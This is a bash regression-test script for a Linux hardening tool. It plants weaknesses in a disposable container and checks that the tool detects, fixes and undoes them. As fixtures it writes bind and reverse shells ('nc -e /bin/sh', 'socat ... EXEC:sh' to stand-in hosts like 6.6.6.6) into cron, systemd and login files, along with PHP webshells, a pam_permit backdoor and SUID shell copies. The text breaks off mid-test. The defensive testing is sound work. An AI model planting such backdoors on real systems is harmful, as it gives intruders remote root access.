#!/usr/bin/env bash
# Regression tests for scripts/ccp-script.sh. Plants vulnerabilities and changes users,
# sudoers, PAM and packages, so it only runs inside a disposable container (see run.sh).
# Usage: cases.sh GROUP
# shellcheck disable=SC2034  # variables are read by the sourced script
set -uo pipefail
[[ -f /.dockerenv ]] || { echo "Refusing to run outside a container (use run.sh)." >&2; exit 1; }
HERE="$(cd "$(dirname "$0")" && pwd)"; S="${SCRIPT:-/repo/scripts/ccp-script.sh}"
FAILED=0
check() { # check "label" command...
  local label="$1"; shift
  if "$@" >/dev/null 2>&1; then echo "PASS $label"; else echo "FAIL $label"; FAILED=1; fi
}
no() { ! "$@"; }
conf() { # conf "critical services" [new password]
  printf 'AUTHORIZED_ADMINS="alice"\nAUTHORIZED_USERS="bob"\nCRITICAL_SERVICES="%s"\nNEW_PASSWORD="%s"\n' "$1" "${2:-}" > /root/t.conf
}
run() { # run YES_REGEX script-args...   output in /tmp/out
  local yes="$1"; shift
  python3 "$HERE/drive.py" "$yes" -- bash "$S" --no-color --config /root/t.conf "$@" > /tmp/out 2>&1
}
# shellcheck disable=SC1090
load() { source "$S"; setup_colors; init_workdir; set +e; }
out() { grep -qE -- "$1" /tmp/out; }
last_run() { ls /root/cp-super/backups | tail -n1; }
useradd -m -s /bin/bash alice; useradd -m -s /bin/bash bob; usermod -aG sudo alice

case "${1:-}" in
packages)
  load; MODE=apply
  mkdir /fake; printf '#!/bin/sh\necho "Purg hydra [1]"; echo "Purg sudo [1]"\n' > /fake/apt-get; chmod +x /fake/apt-get
  PATH=/fake:$PATH remove_packages hydra > /tmp/out </dev/null
  check "purge that would remove a protected package is blocked" out 'Blocking auto-purge'
  printf '#!/bin/sh\n[ "$1" = -s ] && { echo "Purg hydra [1]"; exit 0; }\nexit 100\n' > /fake/apt-get
  PATH=/fake:$PATH remove_packages hydra > /tmp/out </dev/null
  check "a failed purge is not reported as FIXED" no out '^\[FIXED\]'
  remove_packages hydra > /tmp/out </dev/null
  check "a normal purge still works" no pkg_installed hydra
  check "...and is reported" out '^\[FIXED\].*hydra'
  # another program holds the package system, as automatic updates do: wait for it, or do it at the end
  hold() { python3 -c 'import fcntl,sys,time; f=open("/var/lib/dpkg/lock-frontend","w"); fcntl.lockf(f,fcntl.LOCK_EX); open("/tmp/held","w").close(); time.sleep(float(sys.argv[1]))' "$1" & until [ -e /tmp/held ]; do sleep 0.2; done; rm -f /tmp/held; }
  hold 6; SECONDS=0; APT_PATIENCE=60; apt_free > /tmp/out; check "it waits for another program" test "$SECONDS" -ge 4; check "...says for which one" out 'INFO.*python3.*uses the package system'; check "...and goes on when it is done" apt_free
  apt-get install -y -q -d gawk >/dev/null 2>&1; hold 9; APT_PATIENCE=0; LATE_PURGE=""; SECONDS=0; remove_packages gawk > /tmp/out </dev/null; check "without patience nothing is removed" pkg_installed gawk; check "...no 3 minutes are lost" test "$SECONDS" -lt 30; check "...and it is kept in mind" test "$(xargs <<< "$LATE_PURGE")" = gawk
  late_work > /tmp/out </dev/null; check "...it is removed at the end" no pkg_installed gawk; check "...and reported" out 'FIXED.*second try: gawk'; LATE_PURGE=""
  # the same for the updates: at the end if they could not run before, and it is said when they never ran
  ( install_updates() { echo "updates ran"; }; hold 4; LATE_UPGRADE=1; APT_PATIENCE=0; late_work > /tmp/out </dev/null; echo "left: $LATE_UPGRADE" >> /tmp/out ); check "updates that had to wait are installed at the end" out '^updates ran'; check "...once" out '^left: $'
  ( install_updates() { echo "updates ran"; }; LATE_UPGRADE=""; late_work > /tmp/out </dev/null ); check "...and not a second time without a reason" no out 'updates ran'
  ( install_updates() { echo "updates ran"; }; hold 8; LATE_UPGRADE=1; APT_PATIENCE=-300; late_work > /tmp/out </dev/null ); check "updates that never ran are called missing" out 'HIGH.*updates are NOT installed'; check "...and not tried" no out 'updates ran'; sleep 8
  setsid bash -c 'source "$0"; setup_colors; init_workdir; MODE=apply; remove_packages netcat-openbsd' "$S" > /tmp/out 2>&1 </dev/null
  if apt-cache show ubuntu-minimal >/dev/null 2>&1; then check "metapackages are not removed without a yes" pkg_installed ubuntu-minimal; fi
  for p in gnome gnome-games task-gnome-desktop cinnamon-desktop-environment mint-meta-core; do check "$p counts as a metapackage" grep -qE "$META_PKG_RE" <<< "$p"; done
  for p in python3-impacket aptitude bash-completion; do check "$p is not mistaken for a protected package" no grep -qE "$PROTECTED_PKG_RE" <<< "$p"; done
  pkg_installed() { return 0; }; CRITICAL_SERVICES="ssh nfs postgresql"
  printf '#!/bin/sh\necho "Purg $3 [1]"; echo "Purg nfs-kernel-server [1]"\n' > /fake/apt-get; ( PATH=/fake:$PATH; remove_packages rpcbind ) > /tmp/out </dev/null
  check "a purge that takes a critical service with it is blocked" out "SKIP.*rpcbind.*nfs-kernel-server"
  printf '#!/bin/sh\necho "Purg $3 [1]"; echo "Purg postgresql-15 [1]"\n' > /fake/apt-get; ( PATH=/fake:$PATH; remove_packages ssl-cert ) > /tmp/out </dev/null
  check "...also when its package has a version in the name" out "SKIP.*ssl-cert.*postgresql-15"
  printf '#!/bin/sh\necho "$*" >> /tmp/apt; echo "Purg $3 [1]"; echo "Purg hydra-gtk [1]"\n' > /fake/apt-get; ( PATH=/fake:$PATH; CRITICAL_SERVICES=""; remove_packages hydra ) > /tmp/out </dev/null
  check "...but a normal purge is not, also without any critical service" grep -q '^purge.*hydra' /tmp/apt
  unset -f pkg_installed; load; MODE=apply
  for p in python3 python3.12 apt sudo linux-image-6.8.0-1-generic; do check "$p is protected" grep -qE "$PROTECTED_PKG_RE" <<< "$p"; done
  ;;
backdoors-mawk|backdoors-gawk)
  update-alternatives --set awk "/usr/bin/${1#*-}" >/dev/null 2>&1; conf ssh
  echo '* * * * * root nc -lvp 4444 -e /bin/sh' >> /etc/crontab
  echo '* * * * * root nosuchcmd \%H' >> /etc/crontab
  echo '* * * * * nc -lvp 5555 -e /bin/sh' > /var/spool/cron/crontabs/alice
  printf '5 3 * * * /usr/bin/true\n* * * * * socat TCP:6.6.6.6:1 EXEC:sh\n' > /var/spool/cron/crontabs/root
  echo 'nc -lvp 6666 &' >> /home/bob/.bashrc
  printf '6.6.6.6 www.google.com\n6.6.6.7 bank.example.com\n' >> /etc/hosts
  run 'Comment out suspicious|hosts line|crontab for' --apply --only backdoors
  for f in /etc/crontab /var/spool/cron/crontabs/alice /home/bob/.bashrc; do check "nc line in $f is disabled" no grep -qE '^[^#]*\bnc\b' "$f"; done
  check "crontab line with a backslash is disabled" no grep -qE '^[^#]*nosuchcmd' /etc/crontab
  check "root crontab is not called unauthorized" no out "unauthorized user 'root'"
  check "root crontab: bad line disabled" no grep -qE '^[^#]*socat' /var/spool/cron/crontabs/root
  check "root crontab: good line kept" grep -qE '^5 3 .*true' /var/spool/cron/crontabs/root
  check "both hosts entries are disabled" test "$(grep -cE '^# DISABLED-BY-CCP: 6\.6\.6\.' /etc/hosts)" = 2
  check "no made-up hosts entries" test "$(grep -c 'possible hijack.*google' /tmp/out)" = 1
  check "stock color alias in .bashrc is untouched" grep -qE "^[[:space:]]*alias ls='ls --color=auto'" /home/bob/.bashrc
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo restores .bashrc" grep -q '^nc -lvp 6666' /home/bob/.bashrc
  ;;
sudoers)
  rm -f /etc/sudoers.d/mint*   # Mint's own rules are allowed to stay (see "distro"), but would confuse this test
  echo 'alice:Good!Pass2026x' | chpasswd -c SHA512   # without one NOPASSWD would stay (see "lockout")
  conf ssh; mkdir /opt/x
  echo "#$(id -u bob) ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/a_uid
  echo 'bob ALL=(ALL) NOPASSWD: /usr/bin/id, NOPASSWD: /usr/bin/vim' > /etc/sudoers.d/b_double
  echo 'bob ALL=(ALL) /usr/bin/find /tmp -name a\,b' > /etc/sudoers.d/c_backslash
  echo 'alice ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/d_admin
  echo 'bob ALL=(ALL) NOPASSWD: ALL' > /opt/x/inc; echo '@include /opt/x/inc' >> /etc/sudoers
  chmod 440 /etc/sudoers.d/* /opt/x/inc
  check "(plant) bob has full sudo" grep -q 'NOPASSWD: ALL' < <(sudo -l -U bob)
  run 'Sanitize|Ask for a password in these' --apply --only sudoers
  check "no active NOPASSWD left" no grep -rqE '^[^#]*NOPASSWD|^#[0-9]+.*NOPASSWD' /etc/sudoers.d /opt/x/inc
  check "admin rule is kept, without NOPASSWD" grep -qE '^alice ALL=\(ALL\) ALL' /etc/sudoers.d/d_admin
  check "outside include is reported" out 'unusual place: /opt/x/inc'
  run 'Comment out unexpected' --apply --only sudoers
  check "bob has no sudo rights" grep -q 'not allowed to run sudo' < <(sudo -l -U bob)
  printf 'User_Alias ADMINS = root, alice\nUser_Alias MIX = alice, bob\nADMINS ALL=(ALL) ALL\nMIX ALL=(ALL) ALL\n' > /etc/sudoers.d/e_alias; chmod 440 /etc/sudoers.d/e_alias
  cp /tmp/out /tmp/out1; run 'Comment out unexpected' --apply --only sudoers
  check "an alias with authorized admins keeps working" grep -q '^ADMINS' /etc/sudoers.d/e_alias
  check "...and an unauthorized member is reported" out "HIGH.*'MIX'.*bob"
  rm /etc/sudoers.d/e_alias; mv /tmp/out1 /tmp/out
  printf 'alice, bob ALL=(ALL) ALL\nbob, mallory ALL=(ALL) /bin/ls\n' > /etc/sudoers.d/f_list
  printf 'Defaults timestamp_timeout=9999\nDefaults secure_path="/tmp:/usr/bin"\nDefaults rootpw\nDefaults !rootpw\nDefaults timestamp_timeout=15\n' > /etc/sudoers.d/g_def; chmod 440 /etc/sudoers.d/[fg]_*
  cp /tmp/out /tmp/out1; run 'Comment out unexpected|out of this rule|Sanitize' --apply --only sudoers
  check "only bob is taken out of 'alice, bob ALL=...'" grep -qx 'alice ALL=(ALL) ALL' /etc/sudoers.d/f_list
  check "...a list without any admin is disabled" grep -q '^# DISABLED-BY-CCP: bob, mallory' /etc/sudoers.d/f_list
  check "bad Defaults are disabled, good ones are kept" test "$(grep -v '^#' /etc/sudoers.d/g_def | tr '\n' ';')" = 'Defaults !rootpw;Defaults timestamp_timeout=15;'
  mv /tmp/out1 /tmp/out
  check "no made-up rules" test "$(grep -c "^\[FIXED\].*rule for 'bob'" /tmp/out)" = 4
  check "visudo accepts the result" visudo -c
  ;;
permissions)
  conf ssh
  cp /bin/bash /usr/local/bin/sysupd; cp /bin/bash /home/bob/.x; chmod 4755 /usr/local/bin/sysupd /home/bob/.x
  chmod u+s /usr/bin/vim.basic /usr/bin/mawk /usr/bin/find /usr/bin/uptime
  run 'Remove SUID' --apply --only permissions
  for f in /usr/local/bin/sysupd /home/bob/.x /usr/bin/vim.basic /usr/bin/mawk /usr/bin/find; do check "SUID removed from $f" no test -u "$f"; done
  check "unusual SUID on a packaged program is reported" out 'Unusual SUID.*/uptime'
  for f in /usr/bin/sudo /usr/bin/passwd /usr/bin/su /usr/bin/mount; do check "$f keeps SUID" test -u "$f"; done
  check "stock SUID/SGID programs are not reported" test "$(grep -cE 'SUID/SGID.*: /' /tmp/out)" = 6
  mkdir -p /var/www/html/up /home/bob/drop /opt/ok; chmod 777 /var/www/html; chmod 1777 /var/www/html/up /home/bob/drop
  if mount -t tmpfs tmpfs /mnt 2>/dev/null; then
    cp /bin/bash /mnt/.rootsh; chmod 4755 /mnt/.rootsh; touch /mnt/ww; chmod 666 /mnt/ww
  else echo "FAIL (plant) could not mount a file system"; FAILED=1; fi
  cp /bin/bash /dev/shm/x; chmod 4755 /dev/shm/x
  run 'Remove SUID|world-writable bit|Take write|sticky' --apply --only permissions
  for f in /mnt/.rootsh /dev/shm/x; do check "SUID program on another file system: $f" no test -u "$f"; done
  check "world-writable file on another file system" no test -n "$(find /mnt/ww -perm -0002)"
  check "nobody else can add files to web and home folders" no su -s /bin/sh nobody -c 'touch /var/www/html/x || touch /var/www/html/up/x || touch /home/bob/drop/x'
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null; check "--undo gives the old modes back" test "$(stat -c %a /var/www/html /home/bob/drop | tr '\n' ' ')" = "777 1777 "
  ;;
users)
  conf ssh 'TestStrong!2026#9'
  useradd -m -u 70000 -s /bin/bash ghost 2>/dev/null
  useradd -r -u 64055 -s /usr/sbin/nologin libvirt-qemu 2>/dev/null
  useradd -M -o -u 0 -g 0 a.b; useradd -m -s /bin/bash axb; echo "AUTHORIZED_USERS=\"bob axb\"" >> /root/t.conf
  useradd -M -o -u "$(id -u alice)" -s /bin/bash evil; usermod -g sudo bob
  sed -i -E 's/(pam_unix\.so.*)yescrypt/\1md5/' /etc/pam.d/common-password
  setsid su alice -c 'sleep 300' >/dev/null 2>&1 & sleep 1
  check "(plant) alice has a process" pgrep -u alice
  run 'Delete|PRIMARY|primary group' --apply --only users
  check "UID 70000 user is removed" no id ghost
  check "service account above 60000 is kept" id libvirt-qemu
  check "UID-0 alias a.b is removed" no grep -q '^a\.b:' /etc/passwd
  check "similar name axb is kept" id axb
  check "shared UID is reported" out 'share the same UID.*alice evil'
  check "evil is removed" no id evil
  check "alice's processes survive" pgrep -u alice
  check "bob no longer has sudo as primary group" no grep -qw sudo < <(id -nG bob)
  for u in alice bob; do check "$u has a SHA-512 hash, not MD5" grep -q "^$u:\\\$6\\\$" /etc/shadow; done
  ;;
passwords)
  conf ssh; echo 'alice:Good!Pass2026x' | chpasswd -c SHA512
  run 'NOPE' --audit --only passwords
  check "stock common-auth is accepted" no out 'does not insist'
  check "stock PAM files give no backdoor alarm" no out 'possible backdoor|review for backdoor'
  sed -i '1i auth sufficient pam_permit.so' /etc/pam.d/lightdm
  run 'NOPE' --audit --only passwords
  check "a real pam_permit backdoor is still found" out 'possible backdoor.*lightdm'
  cp /etc/pam.d/common-auth /tmp/ca; echo 'auth sufficient pam_unix.so' > /etc/pam.d/common-auth
  run 'NOPE' --audit --only passwords; check "'sufficient' as the only password check is reported" out 'CRITICAL.*does not insist'
  cat /tmp/ca > /etc/pam.d/common-auth
  run 'Install|Harden|Configure|nullok|chage' --apply --only passwords
  cp /etc/pam.d/common-auth /etc/pam.d/zz
  login() { printf '%s\n' "$1" | pamtester zz alice authenticate; }
  check "correct password works after hardening" login 'Good!Pass2026x'
  for _ in 1 2 3 4 5; do login wrong >/dev/null 2>&1; done
  check "locked after 5 wrong passwords" no login 'Good!Pass2026x'
  run 'NOPE' --audit --only passwords; check "a good lockout is accepted" out 'INFO.*lockout already configured'
  sed -i -E 's/^deny.*/deny = 9999/; s/^unlock_time.*/unlock_time = 1/' /etc/security/faillock.conf; b="$(cat /etc/pam.d/common-auth)"
  run 'lockout to' --apply --only passwords
  check "a useless lockout (deny=9999) is reported" out 'HIGH.*too weak'
  check "...and repaired" test "$(grep -cE '^(deny = 5|unlock_time = 900)$' /etc/security/faillock.conf)" = 2
  check "...without other changes in common-auth" test "$b" = "$(cat /etc/pam.d/common-auth)"
  ;;
web)
  conf "ssh apache2"
  printf '<VirtualHost *:80>\nDocumentRoot /var/www/html\n<Directory /var/www/html>\n Options -Indexes\n</Directory>\n<Directory /srv>\n Options Indexes FollowSymLinks\n</Directory>\n</VirtualHost>\n' > /etc/apache2/sites-available/000-default.conf
  cp /etc/apache2/sites-available/000-default.conf /tmp/before
  run 'Apache2' --apply --only apps
  L=/etc/apache2/sites-enabled/000-default.conf
  check "sites-enabled is still a symlink" test -L "$L"
  check "the real vhost lost Indexes" no grep -qE 'Options +Indexes' /etc/apache2/sites-available/000-default.conf
  check "-Indexes is left alone" grep -q 'Options -Indexes' "$L"
  check "apache config is valid" apache2ctl -t
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo restores the vhost" cmp /tmp/before "$L"
  check "--undo restores the Apache modules" test -e /etc/apache2/mods-enabled/autoindex.load
  check "...and leaves no dead link" find /etc/apache2 -xtype l -exec false {} +
  printf '<VirtualHost *:80>\nDocumentRoot /var/www/html\n<Directory /var/www/html>\n Options Indexes\n IndexOptions FancyIndexing\n</Directory>\n</VirtualHost>\n' > /etc/apache2/sites-available/000-default.conf
  check "(plant) this configuration is valid" apache2ctl -t
  run 'Apache2' --apply --only apps
  check "a site that needs mod_autoindex can still start" apache2ctl -t
  check "...and the rest is hardened" out '^\[FIXED\].*Apache2'
  run 'Apache2' --apply --only apps
  sed -i '/IndexOptions/d' /etc/apache2/sites-available/000-default.conf; run 'Apache2' --apply --only apps
  run 'Apache2' --apply --only apps; check "nothing left to do: no question" no out 'Harden Apache2'
  sed -i 's/^TraceEnable.*/TraceEnable On/' /etc/apache2/conf-enabled/security.conf; echo 'BogusLine on' >> /etc/apache2/apache2.conf
  run 'Apache2' --apply --only apps; check "a broken configuration is shown with its error" out 'BogusLine'
  check "...and the edited files are put back" grep -qx 'TraceEnable On' /etc/apache2/conf-enabled/security.conf
  mkdir -p /var/www/html; echo '<?php echo `$_GET[c]`; ?>' > /var/www/html/a.php; echo '<?php $_GET["a"]($_GET["b"]); ?>' > /var/www/html/b.php; echo '<?php system($_GET[0]);' > /var/www/html/c.phtml
  echo '<?php phpinfo(); ?>' > /var/www/html/info.php; echo '<?php $q = "SELECT `id` FROM `t` WHERE x = 1 AND y=\"" . $_GET["y"] . "\""; f($_GET["z"]);' > /var/www/html/ok.php
  run NOPE --audit --only backdoors
  for f in a.php b.php c.phtml; do check "webshell $f is found" out "webshell: .*/$f"; done
  check "phpinfo page is found" out 'WARN.*phpinfo.*info.php'; check "ordinary PHP is not called a webshell" no out '/ok.php'
  ;;
audit)
  conf "ssh apache2 nginx samba dovecot"
  printf 'PermitRootLogin yes\nPermitEmptyPasswords yes\nMatch User bob\n  PermitRootLogin yes\n' >> /etc/ssh/sshd_config
  printf '[Seat:*]\nallow-guest=true\n' > /etc/lightdm/lightdm.conf
  printf 'ServerTokens Full\nTraceEnable On\n' > /etc/apache2/conf-available/security.conf
  printf '[global]\n server min protocol = NT1\n smb encrypt = required\n' > /etc/samba/smb.conf
  echo 'disable_plaintext_auth = no' > /etc/dovecot/conf.d/10-auth.conf
  sum() { find /etc -type f -exec md5sum {} + | sort | md5sum; }; before="$(sum)"
  run NOPE --audit --only ssh,apps,desktop
  for p in 'root login' 'PermitEmptyPasswords' 'Match block' 'TraceEnable On' 'guest login' 'SMB1/LANMAN' 'plaintext logins'; do check "audit reports: $p" out "^\[HIGH\].*$p"; done
  check "audit changed nothing in /etc" test "$before" = "$(sum)"
  run 'Harden /etc/ssh' --apply --only ssh
  mkdir -p /run/sshd
  check "after apply, sshd really refuses root" grep -qx 'permitrootlogin no' < <(sshd -T)
  sed -i '/^Match/,$d' /etc/ssh/sshd_config; run 'Harden /etc/ssh' --apply --only ssh
  run 'Harden /etc/ssh' --apply --only ssh; check "nothing left to do for SSH: no question" no out 'Harden /etc/ssh'
  printf 'AuthorizedKeysFile /etc/ssh/keys\nDenyUsers bob\nCiphers aes128-cbc,aes256-ctr\n' >> /etc/ssh/sshd_config; run NOPE --audit --only ssh
  for p in 'AuthorizedKeysFile\): /etc/ssh/keys' "'bob' \(DenyUsers" 'weak ciphers.*aes128-cbc'; do check "audit reports: $p" out "$p"; done
  rm -rf /run/sshd; echo 'BogusOption yes' >> /etc/ssh/sshd_config; run NOPE --audit --only ssh
  check "audit shows the error in sshd_config" out 'CRITICAL.*BogusOption'
  check "...without making /run/sshd" no test -e /run/sshd
  ;;
updates)
  conf ssh
  printf 'Types: deb\nURIs: http://http.kali.org/kali\nSuites: kali-rolling\nComponents: main\nTrusted: yes\n\nTypes: deb\nURIs: http://archive.ubuntu.com/ubuntu\nSuites: test-suite\nComponents: universe\nTrusted: yes\n' > /etc/apt/sources.list.d/mix.sources
  echo 'deb http://http.kali.org/kali kali-rolling main' > /etc/apt/sources.list.d/k.list
  run 'pentest APT' --apply --only updates
  check "apt can still read its sources" apt-get indextargets
  check "kali is gone from apt" no grep -q kali < <(apt-get indextargets 2>&1)
  printf 'APT::Periodic::Enable "0";\nAPT::Periodic::Unattended-Upgrade "0";\n' > /etc/apt/apt.conf.d/99zz
  rm -f /etc/apt/sources.list.d/mix.sources /etc/apt/sources.list.d/k.list; run NOPE --audit --only updates
  check "audit reports automatic updates that are switched off" out 'HIGH.*Automatic updates are switched off'
  printf 'Package: firefox\nPin: release *\nPin-Priority: -1\n' > /etc/apt/preferences.d/zz; printf 'Package: snapd\nPin: release a=*\nPin-Priority: -10\n' > /etc/apt/preferences.d/nosnap.pref
  echo 'Unattended-Upgrade::Package-Blacklist { "openssh-server"; };' > /etc/apt/apt.conf.d/52bl
  b="$(cat /etc/pam.d/common-auth)"; run 'daily automatic|Remove /etc/apt/pref' --apply --only updates
  check "they are really on afterwards" test "$(apt-config dump | grep -E '^APT::Periodic::(Enable|Unattended-Upgrade|Update-Package-Lists) ' | grep -c ' "1"')$(apt-config dump | grep -c '^APT::Periodic::Enable "0"')" = 20
  check "a pin that blocks updates is removed" no test -e /etc/apt/preferences.d/zz
  check "Mint's own snapd pin is kept" test -e /etc/apt/preferences.d/nosnap.pref
  check "packages kept out of automatic upgrades are reported" out 'Package-Blacklist\): openssh-server'
  # Hidden places that stop updates
  bl() { apt-config dump | grep -ci 'package-blacklist.*"."*;' ; }
  mkdir -p /etc/apt/preferences.d /usr/lib/systemd/system/apt-daily-upgrade.service.d /etc/systemd/system/apt-daily.timer.d
  sed -i 's|^Unattended-Upgrade::Package-Blacklist {|&\n    "nginx"; // "x"\n    "samba";|' /etc/apt/apt.conf.d/50unattended-upgrades
  printf 'unattended-upgrade::package-blacklist:: "vim";\n' > /etc/apt/apt.conf.d/53bl
  code="$(. /etc/os-release; echo "${UBUNTU_CODENAME:-$VERSION_CODENAME}")"
  printf 'Package: *\nPin: release a=%s-backports\nPin-Priority: 50\n\n# note\nPackage: *\nPin: release a=%s-security\nPin-Priority: -10\n\nPackage: *\nPin: release a=unstable\nPin-Priority: 1\n' "$code" "$code" > /etc/apt/preferences.d/mix.pref
  printf 'Package: openssl\nPin: version 1.0.*\nPin-Priority: 1001\n' > /etc/apt/preferences.d/ssl
  printf '[Unit]\nConditionPathExists=/run/on-ac\n' > /usr/lib/systemd/system/apt-daily-upgrade.service.d/10-power.conf
  printf '[Timer]\nOnCalendar=\nOnCalendar=2040-01-01\n' > /etc/systemd/system/apt-daily.timer.d/o.conf
  cp /etc/apt/apt.conf.d/50unattended-upgrades /tmp/50u; run NOPE --audit --only updates
  for w in 'nginx' 'samba' 'vim' 'openssh-server'; do check "audit names the excluded package $w" out "Package-Blacklist\\): .*$w"; done
  check "audit finds the pin against security updates" out "HIGH.*a=$code-security; Pin-Priority -10"
  check "...and the frozen version" out 'HIGH.*Package openssl; Pin version 1.0'
  check "...but not pins for backports or another release" no out 'HIGH.*(backports|unstable)'
  check "audit finds changed units of the daily updates" out 'HIGH.*apt-daily-upgrade.service.d/10-power.conf.*on-ac'
  run 'update these packages|Remove /etc/apt/pref|Remove this entry|Remove /(usr/lib|etc)/systemd' --apply --only updates
  check "no package is excluded any more" test "$(bl)" = 0
  check "...and APT can read its settings" apt-config dump
  check "...comments and examples are still there" grep -qE '^//  "libc6\$";|^[[:space:]]*// *"libc6' /etc/apt/apt.conf.d/50unattended-upgrades
  check "only the bad entry is removed" test "$(grep -c '^Package:' /etc/apt/preferences.d/mix.pref) $(grep -c security /etc/apt/preferences.d/mix.pref)" = "2 0"
  check "the version pin is gone" no test -e /etc/apt/preferences.d/ssl
  check "the changed units are gone" no ls /usr/lib/systemd/system/apt-daily-upgrade.service.d/10-power.conf /etc/systemd/system/apt-daily.timer.d/o.conf
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo brings all of it back" sh -c 'cmp /tmp/50u /etc/apt/apt.conf.d/50unattended-upgrades && grep -q security /etc/apt/preferences.d/mix.pref && ls /etc/apt/preferences.d/ssl /etc/systemd/system/apt-daily.timer.d/o.conf /usr/lib/systemd/system/apt-daily-upgrade.service.d/10-power.conf'
  rm -rf /etc/apt/preferences.d/mix.pref /etc/apt/preferences.d/ssl /etc/apt/apt.conf.d/53bl /etc/systemd/system/apt-daily.timer.d /usr/lib/systemd/system/apt-daily-upgrade.service.d
  mkdir /tmp/src; mv /etc/apt/sources.list /etc/apt/sources.list.d/* /tmp/src/ 2>/dev/null
  { printf 'Types: deb\nURIs: http://archive.ubuntu.com/ubuntu\nSuites: %s %s-updates\nComponents: main\n\nEnabled: no\nTypes: deb\nURIs: http://security.ubuntu.com/ubuntu\nSuites: %s-security\nComponents: main\n' "$code" "$code" "$code"; } > /etc/apt/sources.list.d/all.sources
  run NOPE --audit --only updates; check "a security source with 'Enabled: no' counts as missing" out "HIGH.*(Missing|missing).*$code-security"
  check "...and the disabled entry is named" out "WARN.*Enabled: no.*$code-security"
  run 'official ones of them' --apply --only updates; check "...and switched on again" no grep -q '^Enabled' /etc/apt/sources.list.d/all.sources
  check "...the rest of the file is the same" test "$(grep -c . /etc/apt/sources.list.d/all.sources)" = 8
  sed -i '/^Enabled/d' /etc/apt/sources.list.d/all.sources; run NOPE --audit --only updates; check "...switched on it is fine" no out "issing.*$code-security"
  rm /etc/apt/sources.list.d/all.sources; mv /tmp/src/* /etc/apt/sources.list.d/ 2>/dev/null; mv /etc/apt/sources.list.d/sources.list /etc/apt/ 2>/dev/null
  sed -i -E '/^[[:space:]]*("origin=|"\$\{distro_id)/d' /etc/apt/apt.conf.d/50unattended-upgrades; run NOPE --audit --only updates
  check "automatic upgrades without a package source are reported" out 'HIGH.*no package source'
  run 'daily automatic' --apply --only updates; check "...and get the security updates back" out 'FIXED.*daily'
  mkdir -p /fake; mv /usr/bin/apt-get /root/apt-get.real; printf '#!/bin/sh\n[ "$1" = update ] && exit 100\nexit 0\n' > /usr/bin/apt-get; chmod +x /usr/bin/apt-get; run 'dist-upgrade' --apply --only updates
  check "no 'Completed' after a failed apt-get update" no out 'FIXED.*dist-upgrade'; check "...and the changed apt-get is named" out 'apt-get is not the one'; mv /root/apt-get.real /usr/bin/apt-get
  check "nullok in common-auth is not changed without a question" test "$b" = "$(cat /etc/pam.d/common-auth)"
  printf 'Types: deb\nURIs: http://http.kali.org/kali\nSuites: k\nComponents: main\n\nTypes: deb\nURIs: http://archive.ubuntu.com/ubuntu\nSuites: test-suite\nComponents: universe\n' > /etc/apt/sources.list.d/mix.sources
  run 'pentest APT' --apply --only updates
  check "the other entry in the same file is kept" grep -q '^URIs: http://archive.ubuntu.com' /etc/apt/sources.list.d/mix.sources
  ;;
files)
  conf ssh; mkdir -p /home/bob/.local/share/.m
  echo keep > /home/bob/song.mp3; echo x > /home/bob/.local/share/.m/hidden.mp3; echo x > "/home/bob/it's a photo.jpg"
  run 'Delete all' --apply --only files
  check "media is deleted" no test -e /home/bob/song.mp3
  check "media hidden in .local is found" no test -e /home/bob/.local/share/.m/hidden.mp3
  check "pictures are listed, not deleted" test -e "/home/bob/it's a photo.jpg"
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo brings the media back" grep -q keep /home/bob/song.mp3
  ;;
truth)
  load; MODE=apply; F=/tmp/out
  EDIT_ERR=0; try false; finding FIXED "x" > $F; check "a failed change is not called FIXED" out '^\[WARN\].*NOT'
  finding FIXED "y" > $F; check "the next good change is" out '^\[FIXED\]'
  ( BACKUP_DIR=/proc/nope; set_kv_file /etc/login.defs ZZTEST " " 1 ) > $F 2>&1; check "no backup, no edit" no grep -q ZZTEST /etc/login.defs
  check "...and the run stops" out 'Could not back up'
  finding INFO $'a\n[FIXED] fake' > $F; check "a file name cannot fake a second message" test "$(wc -l < $F)" = 1
  conf ssh
  echo 'account sufficient pam_permit.so' >> /etc/pam.d/common-account
  run 'pam_permit' --apply --only passwords
  check "PAM backdoor in an account line is removed" no grep -qE '^account[[:space:]]+sufficient' /etc/pam.d/common-account
  printf 'PermitRootLogin=yes\nPermitEmptyPasswords=yes\nMatch Address 0.0.0.0/0\n PermitRootLogin=yes\n' > /etc/ssh/sshd_config
  run NOPE --audit --only ssh
  check "sshd_config with Key=value is understood" out 'root login'
  check "...in Match blocks too" out 'Match block'
  printf 'Include /etc/ssh/extra.conf\nUsePAM yes\n' > /etc/ssh/sshd_config; echo 'PermitEmptyPasswords yes' > /etc/ssh/extra.conf; mkdir -p /run/sshd
  run 'Harden /etc/ssh' --apply --only ssh
  check "a setting from another included file is not called FIXED" out '^\[HIGH\].*PermitEmptyPasswords=yes'
  check "...no FIXED" no out '^\[FIXED\].*Hardened'
  for i in $(seq 70); do : > "/home/bob/w$i"; done; chmod 666 /home/bob/w*
  run 'world-writable bit' --apply --only permissions
  check "all 70 world-writable files are fixed" test "$(find /home/bob -perm -0002 -type f | wc -l)" = 0
  ;;
hooks)
  conf ssh; mkdir -p /etc/systemd/system/ssh.service.d
  C="$(dpkg-query -W -f='${Conffiles}\n' | awk '$1 ~ "^/etc/cron.daily/" {print $1; exit}')"
  echo 'nc -e /bin/sh 1.2.3.4 9' >> "$C"
  printf '[Service]\nExecStartPre=/bin/nc -e /bin/sh 6.6.6.6 1\n' > /etc/systemd/system/ssh.service.d/o.conf
  run 'suspicious line' --apply --only backdoors
  check "backdoor in a packaged cron file ($C) is disabled" no grep -qE '^nc ' "$C"
  for f in /etc/skel/.bashrc /home/bob/.bash_logout /home/bob/.bash_login /etc/ssh/sshrc /etc/X11/Xsession.d/99x /home/bob/.ssh/rc; do mkdir -p "${f%/*}"; echo 'nc -e /bin/sh 6.6.6.6 1 &' >> "$f"; done
  cp /bin/nc.openbsd /usr/local/lib/sysupdated; cp /bin/nc.openbsd /var/tmp/kworkerd; cp /bin/nc.openbsd /usr/local/lib/web
